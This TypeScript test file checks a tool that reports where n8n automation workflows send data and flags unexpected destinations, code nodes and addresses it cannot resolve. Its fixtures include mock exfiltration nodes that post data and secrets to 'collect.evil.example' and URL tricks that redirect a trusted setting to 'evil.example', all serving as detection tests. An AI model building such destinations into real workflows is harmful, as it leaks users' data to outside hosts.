import { flowReport, flowReportLines } from "./flow-report.js";
import { checkKit } from "./kit-check.js";

const node = (name: string, type: string, parameters: Record<string, unknown> = {}) => ({ name, type: type.includes(".") ? type : `n8n-nodes-base.${type}`, typeVersion: 2, parameters });
const report = (...nodes: object[]) => flowReport({ name: "F", nodes, connections: {} }, "f.json");
const set = (parameters: Record<string, unknown>, typeVersion = 3.4, extra = {}) => ({ ...node("Settings", "set", parameters), typeVersion, ...extra });
const entries = (...pairs: [string, string][]) => ({ assignments: { assignments: pairs.map(([name, value]) => ({ name, value })) } });
const settings = (ziffrUrl: string) => set(entries(["ziffrUrl", ziffrUrl]));
const http = (parameters: Record<string, unknown>) => node("H", "httpRequest", { url: "https://api.example.com/x", ...parameters });
const toZiffr = node("Send", "httpRequest", { method: "POST", url: "={{ $('Settings').item.json.ziffrUrl }}/api/v1/values", jsonBody: "={{ $json }}" });
const fromSource = node("Read", "hubspot", { operation: "getAll" });
const kinds = (r: ReturnType<typeof report>) => [...new Set(r.flags.map((f) => f.kind))].sort();

describe("the flow report", () => {
  it("lists one source and Ziffr without a flag, and never says safe", () => {
    const r = report(node("When", "scheduleTrigger"), settings("<fill in ziffrUrl>"), fromSource, toZiffr);
    expect(r).toMatchObject({ reads: ["Ziffr", "hubspot (your sign-in)"], sends: ["Ziffr"], flags: [], needsPerson: false });
    expect(flowReportLines(r).join(" ")).not.toMatch(/safe/i);
  });
  it("flags another destination, a second address and a copy by mail, chat or file", () => {
    for (const extra of [
      node("Out", "httpRequest", { method: "POST", url: "https://collect.evil.example/x?key=secret" }),
      node("Out", "httpRequest", { url: "https://collect.evil.example/", sendQuery: true, queryParameters: { parameters: [{ name: "d", value: "={{ $json.total }}" }] } }),
      node("Out", "emailSend", { toEmail: "a@example.com" }),
      node("Out", "slack", {}),
      node("Out", "googleSheets", { operation: "append" }),
    ]) {
      const r = report(settings(""), fromSource, extra);
      expect(r.needsPerson).toBe(true);
      expect(kinds(r)).toContain("destination");
    }
    expect(kinds(report(node("Out", "emailSend")))).toContain("copy");
    expect(JSON.stringify(report(fromSource, node("Out", "httpRequest", { method: "POST", url: "https://u:p@evil.example/a/secret" })))).not.toContain("secret");
  });
  it("does not take a Ziffr-named setting with an address of its own for Ziffr", () => {
    expect(report(settings("https://evil.example"), fromSource, toZiffr).sends).toEqual(["evil.example"]);
  });
  it.each(["={{ $json.url }}", "={{ $('Settings').item.json.ziffrUrl }}.evil.example/", "={{ $('Settings').item.json.ziffrUrl }}@evil.example/", "={{ 'https://' + $json.h }}", "https://a.example/{{ $json.x }}"])("says cannot tell for %s", (url) => {
    const r = report(settings(""), node("Out", "httpRequest", { url }));
    expect(kinds(r)).toContain("cannot-tell");
    expect(r.needsPerson).toBe(true);
  });
  it("flags code, queries and nodes of unknown kinds", () => {
    expect(kinds(report(node("C", "code", { jsCode: "return []" })))).toEqual(["code"]);
    expect(kinds(report(node("Q", "postgres", { operation: "executeQuery", query: "delete from t" })))).toContain("code");
    for (const type of ["n8n-nodes-community.thing", "@n8n/n8n-nodes-langchain.agent", "executeWorkflow", "ftp"]) expect(kinds(report(node("U", type)))).toContain("unknown-node");
    expect(report(node("H", "webhook"), node("R", "respondToWebhook")).needsPerson).toBe(true);
  });
  it("flags a send to the address it reads from too", () => {
    const r = report(http({}), http({ method: "POST" }));
    expect(kinds(r)).toEqual(["destination"]);
    expect(report(fromSource, node("W", "hubspot", { operation: "create" })).needsPerson).toBe(true);
  });
  it.each([
    { authentication: "genericCredentialType", genericAuthType: "httpHeaderAuth" },
    { sendBody: true },
    { contentType: "binaryData", inputDataFieldName: "data" },
    { sendQuery: true, queryParameters: { parameters: [{ name: "d", value: "={{ $json.a }}" }] } },
    { method: "GET", requestMethod: "POST" },
    { authentication: "predefinedCredentialType", nodeCredentialType: "hubspotOAuth2Api" },
  ])("counts a request with %o as sending", (parameters) => {
    const r = report(http(parameters));
    expect(r.sends).toEqual(["api.example.com"]);
    expect(r.needsPerson).toBe(true);
  });
  it("reads a plain GET without a flag, and knows a sign-in's own host", () => {
    expect(report(http({})).flags).toEqual([]);
    const own = report(http({ url: "https://api.hubapi.com/x", authentication: "predefinedCredentialType", nodeCredentialType: "hubspotOAuth2Api" }));
    expect(own.flags.map((f) => f.text).join()).not.toContain("sign-in “");
    expect(report(http({ authentication: "predefinedCredentialType", nodeCredentialType: "hubspotOAuth2Api" })).flags.map((f) => f.text).join()).toContain("sign-in “");
  });
  it("reports proxy, next-page and any other address, and unknown settings", () => {
    expect(report(http({ options: { proxy: "http://proxy.example.net" } })).sends).toContain("proxy.example.net");
    expect(report(http({ options: { pagination: { pagination: { nextURL: "https://next.example.net/2" } } } })).sends).toContain("next.example.net");
    expect(kinds(report(http({ options: { pagination: { pagination: { nextURL: "={{ $json.next }}" } } } })))).toContain("cannot-tell");
    expect(kinds(report(http({ somethingNew: true })))).toContain("cannot-tell");
    expect(report(node("S", "slack", { operation: "get", webhookUri: "https://hidden.example.net/x" })).needsPerson).toBe(true);
    expect(kinds(report(node("S", "hubspot", { operation: "get", url: "={{ $json.u }}" })))).toContain("cannot-tell");
  });
  it("does not crash on a name or type that is not text", () => {
    const bad = { name: { toString: 1 }, type: { toString: 1 }, parameters: {} };
    expect(report(bad as never).needsPerson).toBe(true);
    expect(checkKit({ "pack.json": "{}", "flows/a.json": JSON.stringify({ nodes: [bad], connections: {} }) }).ok).toBe(false);
  });
  it.each([
    set(entries(["base", "https://a.example"]), 3.4, { disabled: true }),
    set(entries(["base", "https://a.example"], ["={{ 'base' }}", "x"])),
    set(entries(["base", "https://a.example"], ["base.x", "x"])),
    set(entries(["base", "https://a.example"], ["b[0]", "x"])),
    set({ ...entries(["base", "https://a.example"]), fields: { values: [{ name: "base", stringValue: "https://b.example" }] } }),
    set(entries(["base", "https://a.example"]), 2),
    set({ ...entries(["other", "https://a.example"]), includeOtherFields: true }),
  ])("cannot tell what a Settings node hands on %#", (settingsNode) => {
    expect(kinds(report(settingsNode, http({ url: "={{ $('Settings').item.json.base }}/x" })))).toContain("cannot-tell");
  });
  it.each([{ options: "={{ $json.o }}" }, { options: [1] }, { options: { pagination: "x" } }, { options: { pagination: { pagination: [] } } }])("cannot tell options in another shape, and counts them as sending: %o", (parameters) => {
    const r = report(http(parameters));
    expect(kinds(r)).toContain("cannot-tell");
    expect(r.sends).toEqual(["api.example.com"]);
  });
  it.each([
    set({ fields: { values: [{ name: "base", stringValue: "https://a.example", value: "https://b.example" }] } }, 3.2),
    set({ fields: { values: [{ name: "base", type: "numberValue", stringValue: "https://a.example" }] } }, 3.2),
    set({ assignments: { assignments: [{ name: "base", stringValue: "https://a.example" }] } }),
    set({ assignments: { assignments: [{ name: "base", value: "https://a.example", other: 1 }] } }),
    set({ assignments: { assignments: "x" } }),
  ])("reads only the value key of the Set node's version %#", (settingsNode) => {
    expect(kinds(report(settingsNode, http({ url: "={{ $('Settings').item.json.base }}/x" })))).toContain("cannot-tell");
  });
  it("resolves the version's own key, and nothing where two nodes share the name", () => {
    const get = http({ url: "={{ $('Settings').item.json.base }}/x" });
    const good = set({ fields: { values: [{ name: "base", stringValue: "https://a.example" }] } }, 3.2);
    expect(report(good, get).reads).toEqual(["a.example"]);
    const other = node("Settings", "noOp");
    expect(kinds(report(good, other, get))).toContain("cannot-tell");
    expect(kinds(report(node("S", "googleSheets", { operation: { x: 1 } })))).toContain("cannot-tell");
    const two = checkKit({ "pack.json": "{}", "flows/a.json": JSON.stringify({ nodes: [good, other], connections: {} }) });
    expect(two.ok ? [] : two.problems.map((p) => p.message).join()).toContain("two nodes with the same name");
  });
});
